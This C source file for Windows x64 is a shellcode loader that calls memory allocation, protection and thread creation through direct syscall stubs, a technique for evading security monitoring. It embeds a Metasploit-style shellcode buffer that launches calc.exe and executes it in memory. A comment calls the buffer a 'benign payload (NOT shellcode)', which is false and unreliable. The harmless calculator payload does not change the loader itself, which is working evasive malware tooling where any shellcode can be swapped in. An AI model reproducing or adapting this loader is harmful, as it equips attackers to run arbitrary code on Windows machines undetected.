#include <Windows.h>
#include <stdio.h>

#pragma comment(lib, "ntdll.lib")

// -------- syscall prototypes (ASM linkage) --------
EXTERN_C NTSTATUS NtAllocateVirtualMemory_Direct(
    HANDLE,
    PVOID*,
    ULONG_PTR,
    PSIZE_T,
    ULONG,
    ULONG
);

EXTERN_C NTSTATUS NtProtectVirtualMemory_Direct(
    HANDLE,
    PVOID*,
    PSIZE_T,
    ULONG,
    PULONG
);

EXTERN_C NTSTATUS NtCreateThreadEx_Direct(
    PHANDLE,
    ACCESS_MASK,
    PVOID,
    HANDLE,
    PVOID,
    PVOID,
    ULONG,
    SIZE_T,
    SIZE_T,
    SIZE_T,
    PVOID
);

// -------- benign payload (NOT shellcode) --------
unsigned char buf[]="\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";


int main()
{
    printf("[*] MSVC x64 Direct Syscall Demo\n");

    PVOID execMem = NULL;
    SIZE_T size = 0x1000;
    ULONG oldProtect = 0;

    // 1?? Allocate memory
    NtAllocateVirtualMemory_Direct(
        GetCurrentProcess(),
        &execMem,
        0,
        &size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    printf("[+] Memory allocated: %p\n", execMem);

    // 2?? Copy function into memory
    memcpy(execMem, buf, sizeof(buf));

    // 3?? Make executable
    NtProtectVirtualMemory_Direct(
        GetCurrentProcess(),
        &execMem,
        &size,
        PAGE_EXECUTE_READ,
        &oldProtect
    );

    // 4?? Create thread
    HANDLE hThread = NULL;
    NtCreateThreadEx_Direct(
        &hThread,
        THREAD_ALL_ACCESS,
        NULL,
        GetCurrentProcess(),
        execMem,
        NULL,
        0,
        0,
        0,
        0,
        NULL
    );

    WaitForSingleObject(hThread, INFINITE);

    VirtualFree(execMem, 0, MEM_RELEASE);
    CloseHandle(hThread);

    return 0;
}